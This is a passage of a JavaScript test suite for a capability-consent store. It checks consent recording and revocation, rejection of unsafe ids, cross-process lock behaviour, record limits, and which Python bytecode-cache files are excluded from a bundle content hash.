    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot: otherProject, id: 'cap', contentHash: 'sha512-h' }), false);
  } finally {
    cleanup(home);
    cleanup(projectRoot);
    cleanup(otherProject);
  }
});

test('has: returns false (never throws) for an unsafe capability id', () => {
  const home = tmpDir();
  const projectRoot = realProject();
  try {
    for (const bad of ['__proto__', 'constructor', 'prototype', 'Not-Kebab', 'with space', '../escape']) {
      assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot, id: bad, contentHash: 'sha512-h' }), false, `unsafe id ${bad} → false`);
    }
  } finally {
    cleanup(home);
    cleanup(projectRoot);
  }
});

test('record: rejects an unsafe capability id (prototype-pollution-safe), nothing written', () => {
  const home = tmpDir();
  const projectRoot = realProject();
  try {
    assert.throws(() => consent.recordProjectConsent({ gsdHome: home, projectRoot, id: '__proto__', integrity: 'i', disclosureSignature: 's', contentHash: 'sha512-h' }));
    const store = consent.readConsentStore(home);
    assert.deepStrictEqual(Object.keys(store.records), []);
    assert.strictEqual({}.polluted, undefined);
  } finally {
    cleanup(home);
    cleanup(projectRoot);
  }
});

test('record is idempotent: re-recording the same key overwrites in place (one record)', () => {
  const home = tmpDir();
  const projectRoot = realProject();
  try {
    consent.recordProjectConsent({ gsdHome: home, projectRoot, id: 'cap', integrity: 'i1', disclosureSignature: 's1', contentHash: 'sha512-h1' });
    consent.recordProjectConsent({ gsdHome: home, projectRoot, id: 'cap', integrity: 'i2', disclosureSignature: 's2', contentHash: 'sha512-h2' });
    const onDisk = JSON.parse(fs.readFileSync(consent.consentStorePath(home), 'utf8'));
    assert.strictEqual(Object.keys(onDisk.records).length, 1);
    const key = JSON.stringify({ r: projectRoot, i: 'cap' });
    assert.strictEqual(onDisk.records[key].contentHash, 'sha512-h2');
    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot, id: 'cap', contentHash: 'sha512-h2' }), true);
    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot, id: 'cap', contentHash: 'sha512-h1' }), false);
  } finally {
    cleanup(home);
    cleanup(projectRoot);
  }
});

test('record preserves OTHER existing records (atomic round-trip across multiple caps)', () => {
  const home = tmpDir();
  const projectRoot = realProject();
  try {
    consent.recordProjectConsent({ gsdHome: home, projectRoot, id: 'cap-a', integrity: 'ia', disclosureSignature: 'sa', contentHash: 'sha512-a' });
    consent.recordProjectConsent({ gsdHome: home, projectRoot, id: 'cap-b', integrity: 'ib', disclosureSignature: 'sb', contentHash: 'sha512-b' });
    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot, id: 'cap-a', contentHash: 'sha512-a' }), true);
    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot, id: 'cap-b', contentHash: 'sha512-b' }), true);
  } finally {
    cleanup(home);
    cleanup(projectRoot);
  }
});

test('revoke removes a record (has → false afterward); no-op when absent', () => {
  const home = tmpDir();
  const projectRoot = realProject();
  try {
    consent.recordProjectConsent({ gsdHome: home, projectRoot, id: 'cap', integrity: 'i', disclosureSignature: 's', contentHash: 'sha512-h' });
    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot, id: 'cap', contentHash: 'sha512-h' }), true);
    consent.revokeProjectConsent({ gsdHome: home, projectRoot, id: 'cap' });
    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot, id: 'cap', contentHash: 'sha512-h' }), false, 'record removed by revoke');
    assert.doesNotThrow(() => consent.revokeProjectConsent({ gsdHome: home, projectRoot, id: 'cap' }));
    assert.doesNotThrow(() => consent.revokeProjectConsent({ gsdHome: home, projectRoot, id: 'never' }));
  } finally {
    cleanup(home);
    cleanup(projectRoot);
  }
});

test('revoke leaves OTHER records intact', () => {
  const home = tmpDir();
  const projectRoot = realProject();
  try {
    consent.recordProjectConsent({ gsdHome: home, projectRoot, id: 'cap-a', integrity: 'ia', disclosureSignature: 'sa', contentHash: 'sha512-a' });
    consent.recordProjectConsent({ gsdHome: home, projectRoot, id: 'cap-b', integrity: 'ib', disclosureSignature: 'sb', contentHash: 'sha512-b' });
    consent.revokeProjectConsent({ gsdHome: home, projectRoot, id: 'cap-a' });
    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot, id: 'cap-a', contentHash: 'sha512-a' }), false);
    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot, id: 'cap-b', contentHash: 'sha512-b' }), true, 'sibling record preserved');
  } finally {
    cleanup(home);
    cleanup(projectRoot);
  }
});

// ---------------------------------------------------------------------------
// B — concurrency (CONSENT-CONCURRENCY-1)
// ---------------------------------------------------------------------------

test('two concurrent cross-project consent writes both survive (CONSENT-CONCURRENCY-1)', async () => {
  // revert-fails: if record/revoke did NOT take the consent-store-dir lock around the read-modify-
  // write, two concurrent writers to the same store would lose-update (B reads, A writes, B overwrites
  // with its stale snapshot), and only one record would survive — this assertion would FAIL.
  const { spawn } = require('node:child_process');
  const home = tmpDir();
  const projA = realProject();
  const projB = realProject();
  try {
    const modPath = path.resolve('gsd-core/bin/lib/capability-consent.cjs');
    // Run the two record writes in genuinely separate processes that hit the cross-process O_EXCL
    // lock concurrently (an in-process Promise.all would not exercise the file lock at all).
    const writeIn = (proj, id, hash) => new Promise((resolve, reject) => {
      const code = `require(${JSON.stringify(modPath)}).recordProjectConsent(` +
        `{gsdHome:${JSON.stringify(home)},projectRoot:${JSON.stringify(proj)},id:${JSON.stringify(id)},` +
        `integrity:'i',disclosureSignature:'s',contentHash:${JSON.stringify(hash)}})`;
      const child = spawn(process.execPath, ['-e', code], { stdio: 'ignore' });
      child.on('error', reject);
      child.on('exit', (codeNum) => (codeNum === 0 ? resolve() : reject(new Error(`child exited ${codeNum}`))));
    });
    await Promise.all([
      writeIn(projA, 'cap-a', 'sha512-a'),
      writeIn(projB, 'cap-b', 'sha512-b'),
    ]);
    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot: projA, id: 'cap-a', contentHash: 'sha512-a' }), true, 'project A record survived');
    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot: projB, id: 'cap-b', contentHash: 'sha512-b' }), true, 'project B record survived (no lost update)');
  } finally {
    cleanup(home);
    cleanup(projA);
    cleanup(projB);
  }
});

// ---------------------------------------------------------------------------
// Finding 3 (MEDIUM, #1459): a consent write must NOT proceed UNLOCKED. If the consent-
// store lock cannot be acquired, record/revoke must THROW (never do an unlocked
// read-modify-write → lost update). The lifecycle treats a consent-write failure as
// NON-FATAL + warns (round-2 IC-05), so throwing here is safe (install still succeeds;
// the cap stays inactive until consent can be written).
// ---------------------------------------------------------------------------

// Build a JSON lock body matching the shared lock primitive's shape (so it parses as a real holder).
function consentLockBody({ pid = process.pid, host = os.hostname(), ts = Date.now(), startTime = 'CSTART' } = {}) {
  return JSON.stringify({ token: `${pid}-${ts}-1`, pid, hostname: host, startTime, ts });
}

// Plant a FRESH (under the stale window) lock at the consent-store lock path so acquireConsentLock,
// which must NOT steal a fresh lock, returns null within its attempt budget.
function plantFreshConsentLock(home) {
  const lockPath = consent.consentLockPath(home);
  fs.mkdirSync(path.dirname(lockPath), { recursive: true });
  fs.writeFileSync(lockPath, consentLockBody({ ts: Date.now() }), 'utf8'); // fresh ts → never stolen
  return lockPath;
}

test('finding-3: recordProjectConsent THROWS when the consent lock cannot be acquired (no unlocked write)', () => {
  // revert-fails: if record proceeded UNLOCKED on a failed lock acquire, this assertion would not throw
  // and the store would be mutated without the lock (the lost-update vector). With the fix, a held fresh
  // lock makes acquire return null → record throws and the store is left UNCHANGED.
  const home = tmpDir();
  const projectRoot = realProject();
  try {
    plantFreshConsentLock(home);
    assert.throws(
      () => consent.recordProjectConsent({ gsdHome: home, projectRoot, id: 'cap', integrity: 'i', disclosureSignature: 's', contentHash: 'sha512-h' }),
      /lock/i,
      'record must throw (lock-acquire failure) rather than write unlocked',
    );
    // The store must be UNCHANGED — no record was written (the lock file is not the store file).
    assert.deepStrictEqual(consent.readConsentStore(home), { records: {} }, 'no record written without the lock');
  } finally {
    cleanup(home);
    cleanup(projectRoot);
  }
});

test('finding-3: revokeProjectConsent THROWS when the consent lock cannot be acquired (no unlocked delete)', () => {
  // revert-fails: if revoke proceeded UNLOCKED on a failed lock acquire, it would silently delete (or
  // no-op) without the lock and NOT throw — this assertion would FAIL. With the fix, a held fresh lock
  // makes acquire return null → revoke throws and the existing record is preserved.
  const home = tmpDir();
  const projectRoot = realProject();
  try {
    // Seed a real record FIRST (under a free lock), then plant the fresh lock to block the revoke.
    consent.recordProjectConsent({ gsdHome: home, projectRoot, id: 'cap', integrity: 'i', disclosureSignature: 's', contentHash: 'sha512-h' });
    plantFreshConsentLock(home);
    assert.throws(
      () => consent.revokeProjectConsent({ gsdHome: home, projectRoot, id: 'cap' }),
      /lock/i,
      'revoke must throw (lock-acquire failure) rather than delete unlocked',
    );
    // The record must STILL be present — the blocked revoke did not mutate the store.
    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot, id: 'cap', contentHash: 'sha512-h' }), true, 'record preserved (revoke blocked, no unlocked delete)');
  } finally {
    cleanup(home);
    cleanup(projectRoot);
  }
});

// ---------------------------------------------------------------------------
// Finding 4 (MEDIUM, #1459): the consent lock must use the HARDENED steal protocol
// (shared with the lifecycle lock — pid + process-start-time identity + hard deadman).
// It must NEVER stale-steal a verified-live SAME-host holder, but MUST reclaim a dead
// holder, and must never deadlock. Tests inject deterministic liveness probes.
// ---------------------------------------------------------------------------

function withConsentLockProbes(t, { alive, startTime }) {
  consent._setLockProbes({ isPidAlive: () => alive, getProcessStartTime: () => startTime });
  t.after(() => consent._resetLockProbes());
}

// Backdate both the body ts and the file mtime to a given age (mirrors the lifecycle lock test helper).
function ageConsentLock(lockPath, ageMs, body) {
  let written = body;
  try {
    const obj = JSON.parse(body);
    if (obj && typeof obj === 'object' && 'ts' in obj) { obj.ts = Date.now() - ageMs; written = JSON.stringify(obj); }
  } catch { /* not JSON */ }
  fs.writeFileSync(lockPath, written, 'utf8');
  const t = new Date(Date.now() - ageMs);
  fs.utimesSync(lockPath, t, t);
}

test('finding-4: the consent lock does NOT stale-steal a VERIFIED-LIVE same-host holder (no lost update)', (t) => {
  // revert-fails: the OLD consent lock stole any holder older than 60s using mtime ALONE, so a stale-
  // but-live writer would be stolen here → record would SUCCEED (no throw) and overwrite the live
  // writer's store. With the hardened protocol, a verified-live holder is sacrosanct → acquire returns
  // null → record throws and the planted lock body is untouched.
  const home = tmpDir();
  const projectRoot = realProject();
  try {
    withConsentLockProbes(t, { alive: true, startTime: 'CSTART' }); // pid alive + start-time MATCH → verified-live
    const lockPath = consent.consentLockPath(home);
    fs.mkdirSync(path.dirname(lockPath), { recursive: true });
    const body = consentLockBody({ startTime: 'CSTART' });
    ageConsentLock(lockPath, 2 * 60 * 1000, body); // 2 min old (past the 60s stale window)
    const original = fs.readFileSync(lockPath, 'utf8');
    assert.throws(
      () => consent.recordProjectConsent({ gsdHome: home, projectRoot, id: 'cap', integrity: 'i', disclosureSignature: 's', contentHash: 'sha512-h' }),
      /lock/i,
      'a verified-live holder must NOT be stolen (record cannot acquire → throws)',
    );
    assert.strictEqual(fs.readFileSync(lockPath, 'utf8'), original, 'the verified-live consent lock body must be untouched');
  } finally {
    cleanup(home);
    cleanup(projectRoot);
  }
});

test('finding-4: the consent lock RECLAIMS a dead same-host holder (fast local recovery, no deadlock)', (t) => {
  // revert-fails: if the hardened protocol never reclaimed a dead holder (e.g. deadman-only with no
  // dead-pid fast path), a crashed writer's stale lock would block this record forever → it would throw
  // and the record would never be written. With dead-pid fast recovery, acquire steals the dead lock and
  // record SUCCEEDS — this assertion (record present) would FAIL under a never-reclaim regression.
  const home = tmpDir();
  const projectRoot = realProject();
  try {
    withConsentLockProbes(t, { alive: false, startTime: 'CSTART' }); // pid DEAD → not verified-live → steal-eligible
    const lockPath = consent.consentLockPath(home);
    fs.mkdirSync(path.dirname(lockPath), { recursive: true });
    ageConsentLock(lockPath, 2 * 60 * 1000, consentLockBody({ startTime: 'CSTART' })); // stale (>60s), dead pid
    assert.doesNotThrow(
      () => consent.recordProjectConsent({ gsdHome: home, projectRoot, id: 'cap', integrity: 'i', disclosureSignature: 's', contentHash: 'sha512-h' }),
      'a dead holder must be reclaimed so record proceeds',
    );
    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot, id: 'cap', contentHash: 'sha512-h' }), true, 'record written after reclaiming the dead holder');
  } finally {
    cleanup(home);
    cleanup(projectRoot);
  }
});

// ---------------------------------------------------------------------------
// B — MAX_RECORDS enforced at WRITE (CONSENT-MAXRECORDS-WRITE-1)
// ---------------------------------------------------------------------------

test('exactly MAX_RECORDS records can be written; the (MAX+1)th NEW key is refused at write', () => {
  // revert-fails: if recordProjectConsent did not enforce MAX_RECORDS BEFORE the write, the (MAX+1)th
  // write would succeed and the on-disk store would exceed the cap (a store readConsentStore would
  // then refuse wholesale), so this throw assertion would FAIL.
  const home = tmpDir();
  try {
    const MAX = consent.MAX_RECORDS;
    // Seed the store on disk at exactly MAX records (cheaper than MAX real lock cycles).
    // Use path.resolve() for the seed keys so they match the normalization that production
    // applies via consentProjectRoot (realpathSync fallback → path.resolve). On Windows,
    // path.resolve('/p0') === 'C:\\p0', so a raw '/p0' key would NOT match the production
    // lookup and the re-record below would be treated as a NEW key → false cap-full throw.
    fs.mkdirSync(path.join(home, '.gsd'), { recursive: true });
    const records = {};
    for (let i = 0; i < MAX; i++) {
      const r = path.resolve(`/p${i}`);
      records[JSON.stringify({ r, i: `cap${i}` })] = { projectRoot: r, id: `cap${i}`, scope: 'project', integrity: 'i', disclosureSignature: 's', contentHash: 'sha512-x', consentedAt: '2026-01-01T00:00:00Z' };
    }
    fs.writeFileSync(consent.consentStorePath(home), JSON.stringify({ version: '1', records }), 'utf8');
    assert.strictEqual(Object.keys(consent.readConsentStore(home).records).length, MAX, 'store seeded at the cap');
    // A re-record of an EXISTING key does NOT grow the store → allowed even at the cap.
    const existingProj = path.resolve('/p0');
    assert.doesNotThrow(() => consent.recordProjectConsent({ gsdHome: home, projectRoot: existingProj, id: 'cap0', integrity: 'i', disclosureSignature: 's', contentHash: 'sha512-new' }));
    // Adding a NEW key when already at the cap is refused with a clear 'full' error.
    const fresh = realProject();
    try {
      assert.throws(() => consent.recordProjectConsent({ gsdHome: home, projectRoot: fresh, id: 'overflow', integrity: 'i', disclosureSignature: 's', contentHash: 'sha512-of' }), /full|maximum/i);
    } finally {
      cleanup(fresh);
    }
  } finally {
    cleanup(home);
  }
});

// ---------------------------------------------------------------------------
// B — WIN-3 space-boundary disk-key collision-safety
// ---------------------------------------------------------------------------

test('WIN-3: roots containing spaces are keyed unambiguously on disk (no collision/mangling)', () => {
  // revert-fails: the on-disk key is the unambiguous JSON-object form {"r":<realRoot>,"i":<id>}. If a
  // regression reverted to a delimiter-joined disk key that does not survive a space in the path (the
  // Windows `C:\Users\John Smith\...` case) — e.g. a `<root> <id>` space-join later parsed by
  // splitting on the space, or any encoding that loses the root/id boundary when the root has a space
  // — two distinct space-containing roots would alias and one record would be clobbered, making the
  // record-count and one of the has-checks below FAIL. The JSON-object key keeps every pair distinct.
  const home = tmpDir();
  try {
    const r1 = '/tmp/space root one';   // path containing spaces (Windows-style)
    const r2 = '/tmp/space root one x'; // a DIFFERENT root extending r1 past a space boundary
    consent.recordProjectConsent({ gsdHome: home, projectRoot: r1, id: 'cap-a', integrity: 'i', disclosureSignature: 's', contentHash: 'sha512-1' });
    consent.recordProjectConsent({ gsdHome: home, projectRoot: r2, id: 'cap-b', integrity: 'i', disclosureSignature: 's', contentHash: 'sha512-2' });
    const onDisk = JSON.parse(fs.readFileSync(consent.consentStorePath(home), 'utf8'));
    assert.strictEqual(Object.keys(onDisk.records).length, 2, 'two distinct records, no disk-key collision');
    assert.ok(onDisk.records[JSON.stringify({ r: path.resolve(r1), i: 'cap-a' })], 'r1 (space path) record keyed unambiguously');
    assert.ok(onDisk.records[JSON.stringify({ r: path.resolve(r2), i: 'cap-b' })], 'r2 (space path) record keyed unambiguously');
    // Both are independently retrievable (the lookup re-keys via the canonical NUL key).
    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot: r1, id: 'cap-a', contentHash: 'sha512-1' }), true);
    assert.strictEqual(consent.hasProjectConsent({ gsdHome: home, projectRoot: r2, id: 'cap-b', contentHash: 'sha512-2' }), true);
  } finally {
    cleanup(home);
  }
});

// ---------------------------------------------------------------------------
// #3631: bundleContentHash excludes Python bytecode-cache noise from the DIGEST, so that
// running a Python-backed capability's own test suite — which writes __pycache__ inside
// the bundle — does not flip the recomputed hash and silently deactivate consent.
//
// The exclusion is deliberately NARROW, because this digest is a consent binding and every
// excluded byte is a byte that can change post-consent without detection:
//   - a DIRECTORY named __pycache__ / .pytest_cache has only its TAG_DIR marker suppressed;
//     the walk STILL RECURSES and hashes every non-excluded child (so __pycache__/run.js
//     stays bound). Skipping recursion would make it a permanently unhashed region that a
//     declared hook script could point into.
//   - a FILE ending .pyc/.pyo is excluded ONLY when its parent basename is exactly
//     __pycache__. Elsewhere it stays bound: a legacy sourceless .pyc IS importable.
//   - a regular FILE named __pycache__, and a DIRECTORY named x.pyc, are ordinary content
//     and stay bound — marker suppression is directory-only, the suffix rule file-only.
// Exclusion applies AFTER the lstat/symlink fail-closed rejection, and excluded entries
// still count toward BUNDLE_MAX_FILES / BUNDLE_MAX_TOTAL_BYTES.
//
// Deliberately NOT excluded: node_modules, dist, build — their contents ARE executed, so
// excluding them would break the consent binding for real executable surfaces.
// ACCEPTED RESIDUAL RISK (see the ADR-2363 amendment): CPython's default timestamp
// invalidation checks a cached pyc only against its source's mtime+size, both forgeable by
// anyone who can already write to the bundle — so a forged __pycache__/mod.pyc matching an
// unmodified mod.py executes without moving the digest. Accepted knowingly; NOT excused by
// any claim that CPython validates bytecode against source content (it does not).
// ---------------------------------------------------------------------------

test('#3631: an EMPTY __pycache__/ directory does not change the bundle hash', (t) => {
  // This is the TAG_DIR-marker trigger: collectBundleEntries pushes a {kind:'dir'} entry for EVERY
  // directory (including empty ones) and bundleContentHash emits a TAG_DIR marker for it. A fix that
  // only filters *.pyc file CONTENT and still emits the DIR marker for an empty __pycache__/ leaves
  // this red — the exclusion must be by basename, applied to the dir entry itself, not just its files.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  const before = consent.bundleContentHash(dir);
  fs.mkdirSync(path.join(dir, '__pycache__'), { recursive: true }); // EMPTY — no .pyc inside yet
  const after = consent.bundleContentHash(dir);
  assert.strictEqual(after, before, 'an empty __pycache__ directory must not change the hash');
});

test('#3631: hooks/__pycache__/check.cpython-313.pyc does not change the hash', (t) => {
  const dir = makeBundle({ manifest: { id: 'cap', role: 'feature', version: '1.0.0', hooks: [{ event: 'PostToolUse', script: 'hooks/check.js' }] }, script: 'console.log(1)' });
  t.after(() => cleanup(dir));
  const before = consent.bundleContentHash(dir);
  fs.mkdirSync(path.join(dir, 'hooks', '__pycache__'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'hooks', '__pycache__', 'check.cpython-313.pyc'), Buffer.from([5, 6, 7]));
  const after = consent.bundleContentHash(dir);
  assert.strictEqual(after, before, '__pycache__ nested under hooks/ must not change the hash');
});

test('#3631: __pycache__ under an existing tests/ dir does not change the hash (isolated from the tests/-dir-creation variable)', (t) => {
  // Creating the NEW tests/ dir itself legitimately changes the hash (it is not excluded), so tests/ is
  // pre-created WITH a real file BEFORE the baseline snapshot — only the __pycache__ add is under test.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  fs.mkdirSync(path.join(dir, 'tests'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'tests', 'test_x.py'), 'def test_x():\n    assert True\n', 'utf8');
  const before = consent.bundleContentHash(dir);
  fs.mkdirSync(path.join(dir, 'tests', '__pycache__'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'tests', '__pycache__', 'test_x.pyc'), Buffer.from([1, 2, 3]));
  const after = consent.bundleContentHash(dir);
  assert.strictEqual(after, before, '__pycache__ under an already-present tests/ dir must not change the hash');
});

test('#3631 (post-hardening): .pytest_cache/CACHEDIR.TAG DOES change the hash — only the dir MARKER is suppressed', (t) => {
  // Hardened semantics: exclusion suppresses the TAG_DIR marker for a __pycache__/.pytest_cache
  // directory, but the walk still RECURSES into it and hashes every non-excluded child. Suppressing
  // the whole subtree would create an unhashed region a declared surface could point into (the HIGH
  // finding closed below) — this is a deliberate, documented limitation, not a gap.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  const before = consent.bundleContentHash(dir);
  fs.mkdirSync(path.join(dir, '.pytest_cache'), { recursive: true });
  fs.writeFileSync(path.join(dir, '.pytest_cache', 'CACHEDIR.TAG'), 'Signature: 8a477f597d28d172789f06886806bc55\n', 'utf8');
  const after = consent.bundleContentHash(dir);
  assert.notStrictEqual(after, before, '.pytest_cache/CACHEDIR.TAG content is still bound to the hash even though the dir marker is suppressed');
});

test('#3631 (post-hardening): .DS_Store at the bundle root DOES change the hash — deliberately NOT excluded', (t) => {
  // .DS_Store is deliberately NOT on the exclusion list. Excluding a filename means a permanently
  // unhashed name that a declared hook `script` could point into (e.g. `hooks/.DS_Store`, which the
  // validator's __pycache__/.pytest_cache/.pyc/.pyo rejection does not cover), and it is unrelated to
  // #3631's reported symptom (Python bytecode caching from a test run). Stays bound like any other file.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  const before = consent.bundleContentHash(dir);
  fs.writeFileSync(path.join(dir, '.DS_Store'), Buffer.from([0, 0, 0, 1, 2, 3]));
  const after = consent.bundleContentHash(dir);
  assert.notStrictEqual(after, before, '.DS_Store must still change the hash — it is not excluded');
});

test('#3631 (post-hardening): a REGULAR FILE literally named __pycache__ at the bundle root DOES change the hash', (t) => {
  // Marker suppression applies to DIRECTORIES only. A file wearing the __pycache__ name is ordinary
  // content — the walk must still bind it, and must not choke on the kind mismatch.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  const before = consent.bundleContentHash(dir);
  fs.writeFileSync(path.join(dir, '__pycache__'), 'not actually a directory', 'utf8');
  let after;
  assert.doesNotThrow(() => { after = consent.bundleContentHash(dir); }, 'a file named __pycache__ must not throw');
  assert.notStrictEqual(after, before, 'a regular FILE named __pycache__ is ordinary content and must change the hash');
});

test('#3631 (post-hardening): stray.pyc at the bundle ROOT (not under any __pycache__) DOES change the hash', (t) => {
  // A legacy sourceless .pyc outside __pycache__ IS importable by CPython, so it must stay bound to
  // the digest. Only __pycache__-resident bytecode (whose parent dir basename is exactly
  // __pycache__) is excluded by suffix; a stray .pyc elsewhere is hashed like any other file.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  const before = consent.bundleContentHash(dir);
  fs.writeFileSync(path.join(dir, 'stray.pyc'), Buffer.from([9, 9, 9]));
  const after = consent.bundleContentHash(dir);
  assert.notStrictEqual(after, before, 'a root-level .pyc file (not under __pycache__) must still change the hash — it is legacy-importable content');
});

test('#3631: a bundle whose ONLY added content is __pycache__/mod.pyc hashes IDENTICALLY to before that dir existed, and does not throw', (t) => {
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  const before = consent.bundleContentHash(dir);
  fs.mkdirSync(path.join(dir, '__pycache__'), { recursive: true });
  fs.writeFileSync(path.join(dir, '__pycache__', 'mod.pyc'), Buffer.from([1, 2, 3, 4]));
  let after;
  assert.doesNotThrow(() => { after = consent.bundleContentHash(dir); }, 'adding only __pycache__/mod.pyc must not throw');
  assert.strictEqual(after, before, 'adding only __pycache__/mod.pyc must be a full no-op on the digest');
});

test('#3631 (GREEN — must stay green: anti-regression control): modifying a REAL source file still changes the hash', (t) => {
  // Proves the fix NARROWS the hash rather than gutting it — an actual code-content edit must still be
  // observable to the binding once the __pycache__/.pyc noise is excluded.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  fs.mkdirSync(path.join(dir, 'scripts'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'scripts', 'm.py'), 'print("v1")\n', 'utf8');
  const before = consent.bundleContentHash(dir);
  fs.writeFileSync(path.join(dir, 'scripts', 'm.py'), 'print("v2")\n', 'utf8');
  const after = consent.bundleContentHash(dir);
  assert.notStrictEqual(after, before, 'a real source-file content edit must still change the hash');
});

test('#3631 (GREEN — must stay green): adding node_modules/pkg/index.js changes the hash (node_modules is deliberately NOT excluded)', (t) => {
  // node_modules holds code that is actually executed/required at runtime — excluding it would break the
  // consent binding for real executable content. Only __pycache__/.pytest_cache/*.pyc/*.pyo (the latter
  // two only when nested directly under __pycache__) are excluded; node_modules, dist, and build are NOT
  // on that list and must keep binding the hash.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  const before = consent.bundleContentHash(dir);
  fs.mkdirSync(path.join(dir, 'node_modules', 'pkg'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'node_modules', 'pkg', 'index.js'), 'module.exports = 1;\n', 'utf8');
  const after = consent.bundleContentHash(dir);
  assert.notStrictEqual(after, before, 'node_modules content must still bind the hash');
});

test('#3631 (GREEN — must stay green, boundary): excluded .pyc entries still count toward BUNDLE_MAX_FILES (limit-1 / limit / limit+1)', (t) => {
  // The digest excludes __pycache__/*.pyc CONTENT, but the walk's entry-count cap must still see every
  // entry (excluded or not) BEFORE exclusion is applied — the caps guard the walk itself (DoS/memory
  // bound), the digest answers a separate question. Padding must be GENUINELY excluded to prove that
  // property: a ROOT-level f{i}.pyc is NOT excluded (its parent is not __pycache__ — see the sibling
  // "stray.pyc at the bundle ROOT" test above), so it would prove nothing about excluded entries. The
  // padding here lives under __pycache__/f{i}.pyc, which the digest never binds, while the count cap
  // still sees it. The real cap is BUNDLE_MAX_FILES (default BUNDLE_MAX_FILES_DEFAULT = 100_000 in
  // src/capability-consent.cts:117) — too large to materialize cheaply in a test, so this drives the
  // exported `_setBundleMaxFilesForTest` seam (the same seam the existing "finding 2" cap tests above
  // use) down to a small CAP and proves the exact boundary.
  //
  // Entry arithmetic (confirmed by executing the built lib, not by reasoning): a bundle built from
  // capability.json + an empty __pycache__/ dir + N excluded .pyc files inside it has
  // 1 [capability.json] + 1 [the __pycache__ DIRECTORY dirent itself — its marker is suppressed but the
  // walk still counts the dirent and still recurses] + N [f{i}.pyc files] = N + 2 total entries.
  const CAP = 5;
  const restore = consent._setBundleMaxFilesForTest(CAP);
  t.after(restore);

  const build = (pycCount) => {
    const bdir = makeBundle({});
    fs.mkdirSync(path.join(bdir, '__pycache__'), { recursive: true });
    for (let i = 0; i < pycCount; i++) {
      fs.writeFileSync(path.join(bdir, '__pycache__', `f${i}.pyc`), Buffer.from([i]));
    }
    return bdir;
  };

  const dirBelow = build(CAP - 3); // total entries = 1 + 1 + (CAP-3) = CAP-1
  t.after(() => cleanup(dirBelow));
  assert.doesNotThrow(() => consent.bundleContentHash(dirBelow), 'limit-1 total entries (capability.json + __pycache__ dir + genuinely-excluded .pyc padding) must not throw');

  const dirAt = build(CAP - 2); // total entries = 1 + 1 + (CAP-2) = CAP
  t.after(() => cleanup(dirAt));
  assert.doesNotThrow(() => consent.bundleContentHash(dirAt), 'exactly-limit total entries (capability.json + __pycache__ dir + genuinely-excluded .pyc padding) must not throw');

  const dirOver = build(CAP - 1); // total entries = 1 + 1 + (CAP-1) = CAP+1
  t.after(() => cleanup(dirOver));
  assert.throws(
    () => consent.bundleContentHash(dirOver),
    /exceeds|refusing/i,
    'limit+1 total entries must still throw even though every .pyc padding entry is excluded from the digest — caps guard the WALK, not the digest',
  );
});

test('#3631 (GREEN — must stay green, boundary): an EXCLUDED __pycache__/*.pyc file still trips BUNDLE_MAX_TOTAL_BYTES', (t) => {
  // Exclusion answers "does this bind the digest?", never "is this safe to read unbounded?" — an
  // excluded file's bytes must still count toward BUNDLE_MAX_TOTAL_BYTES (src/capability-consent.cts:105,
  // 16 MiB), or exclusion becomes an unbounded-bytes DoS hole. Uses a SPARSE file (fs.truncateSync) well
  // beyond any plausible cap so the assertion never hardcodes the exact byte constant — it costs no real
  // disk or CPU time (no 32 MiB buffer is ever written).
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  fs.mkdirSync(path.join(dir, '__pycache__'), { recursive: true });
  const bigPath = path.join(dir, '__pycache__', 'big.pyc');
  fs.writeFileSync(bigPath, Buffer.alloc(0));
  fs.truncateSync(bigPath, 32 * 1024 * 1024); // sparse — well past the 16 MiB cap, no real bytes written
  assert.throws(
    () => consent.bundleContentHash(dir),
    /bundle size exceeds \d+ bytes \(refusing\)/,
    'an EXCLUDED __pycache__/*.pyc file must still trip BUNDLE_MAX_TOTAL_BYTES even though its content never reaches the digest',
  );
});

test('#3631 (security pin — parent-threading precision): __pycache__/sub/x.pyc stays HASHED — its parent is "sub", not "__pycache__"', (t) => {
  // The single most valuable missing pin (isolated review finding): the .pyc/.pyo suffix exclusion is
  // gated on the IMMEDIATE parent directory basename, threaded down one level at a time through the
  // recursive walk. A .pyc two levels under __pycache__ must NOT be excluded — only a .pyc whose direct
  // parent is __pycache__ itself is.
  const dir = makeBundle({});
  t.after(() => cleanup(dir));
  const before = consent.bundleContentHash(dir);
  fs.mkdirSync(path.join(dir, '__pycache__', 'sub'), { recursive: true });
  fs.writeFileSync(path.join(dir, '__pycache__', 'sub', 'x.pyc'), Buffer.from([1, 2, 3]));
  const after = consent.bundleContentHash(dir);
  assert.notStrictEqual(after, before, '__pycache__/sub/x.pyc must still change the hash — its parent basename is "sub", not "__pycache__"');
});

test('#3631 (security pin): .pytest_cache/y.pyc stays HASHED — the .pyc suffix rule never gates on .pytest_cache', (t) => {
  // The PYCACHE_PARENT_BASENAME gate for the .pyc/.pyo suffix rule is exactly "__pycache__", never
